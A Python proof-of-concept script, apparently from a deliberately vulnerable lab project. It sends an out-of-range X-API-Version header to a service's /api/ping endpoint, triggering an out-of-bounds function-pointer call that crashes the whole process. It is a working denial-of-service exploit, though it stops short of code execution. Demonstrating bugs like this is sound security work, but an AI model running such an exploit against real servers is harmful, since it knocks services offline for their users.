#!/usr/bin/env python3
"""v3 Front PoC: out-of-bounds function-pointer-table read+call in the
/api/ping dispatch (services/front/vuln.hpp).

`X-API-Version` indexes `g_ping_table[3]` directly with no range check.
In-bounds values (0-2) select a real handler; anything else reads
whatever 8 bytes sit adjacent to the table in memory and calls them as
a function pointer. Canary + PIE + full RELRO are all on for v3, so
this is meaningfully harder to turn into a reliable control-flow
hijack than v1's flat stack overflow -- this PoC demonstrates the
memory-safety violation (the process crashes/dies) rather than
weaponizing it into RCE, matching the project's agreed PoC scope.

Usage:
    v3_type_confusion_dispatch.py --base-url http://127.0.0.1:8092
"""
import argparse
import sys

import requests


def ping(base_url, version, timeout=3):
    return requests.get(f"{base_url}/api/ping", headers={"X-API-Version": str(version)}, timeout=timeout)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base-url", default="http://127.0.0.1:8092")
    args = ap.parse_args()

    for v in (0, 1, 2):
        r = ping(args.base_url, v)
        assert r.status_code == 200, f"in-bounds version {v} should work, got {r.status_code}"
    print("[+] in-bounds X-API-Version values (0-2) work normally")

    try:
        ping(args.base_url, 999999)
        crashed = False
    except requests.RequestException:
        crashed = True

    if not crashed:
        print("[-] out-of-bounds version did not crash the process -- bug may be patched", file=sys.stderr)
        return 1

    try:
        ping(args.base_url, 0, timeout=2)
        print("[-] front is still serving requests after the OOB call -- unexpected", file=sys.stderr)
        return 1
    except requests.RequestException:
        print("[+] confirmed: an out-of-range X-API-Version crashed Front (OOB function-pointer "
              "table read+call) -- the whole process is now down, not just this request")
        return 0


if __name__ == "__main__":
    sys.exit(main())
